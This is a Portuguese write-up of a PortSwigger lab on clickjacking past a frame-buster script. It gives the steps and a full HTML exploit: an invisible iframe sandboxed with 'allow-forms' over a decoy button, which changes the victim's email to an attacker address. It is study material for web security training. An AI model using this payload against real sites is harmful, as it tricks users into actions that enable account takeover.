# Lab 03 — Clickjacking with a Frame Buster Script

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/clickjacking/lab-frame-buster-script
**Categoria:** Clickjacking

## Objetivo

Contornar script frame-buster usando o atributo `sandbox="allow-forms"` do HTML5.

## Vulnerabilidade

O site alvo tem um script frame-buster que detecta quando está dentro de um iframe e redireciona para si mesmo (`window.top.location = window.self.location`). O atributo `sandbox` do HTML5 sem `allow-scripts` desativa JavaScript do iframe, neutralizando o frame-buster. Com `allow-forms` ainda é possível submeter formulários.

## Passos para resolver

1. Tentar iframe normal → confirmar que frame-buster redireciona (iframe exibe página fora do frame)
2. Adicionar `sandbox="allow-forms"` → confirmar que iframe carrega corretamente sem redirecionar
3. Calibrar posição do decoy sobre o botão alvo (usar `opacity: 0.5`)
4. Mudar opacity para `0.0001` e entregar à vítima

## Exploit / Payload

```html
<style>
  iframe {
    position: relative;
    width: 700px;
    height: 500px;
    opacity: 0.0001;
    z-index: 2;
  }
  div {
    position: absolute;
    top: 385px;        /* ajustar para coincidir com botão alvo */
    left: 80px;
    z-index: 1;
    font-size: 24px;
    font-weight: bold;
  }
</style>
<div>Click me</div>
<!--
  sandbox="allow-forms":
    - DESATIVA scripts (frame-buster neutralizado)
    - PERMITE submissão de formulários (ação do clickjacking funciona)
  Parâmetro email pré-preenchido na URL
-->
<iframe sandbox="allow-forms"
        src="https://SEU-LAB-ID.web-security-academy.net/my-account?email=pwned@attacker.com">
</iframe>
```

## Por que funciona

Frame-buster scripts são uma defesa client-side que tenta escapar de iframes via JavaScript. O HTML5 introduziu o atributo `sandbox` para iframes, que cria um ambiente de execução restrito. Quando `sandbox` está presente sem `allow-scripts`, nenhum JavaScript é executado dentro do iframe — isso silencia o frame-buster antes que ele possa redirecionar. O valor `allow-forms` preserva a capacidade de submeter formulários HTML, que é o único comportamento necessário para o clickjacking funcionar. O atacante neutraliza a defesa e mantém a funcionalidade de que precisa.
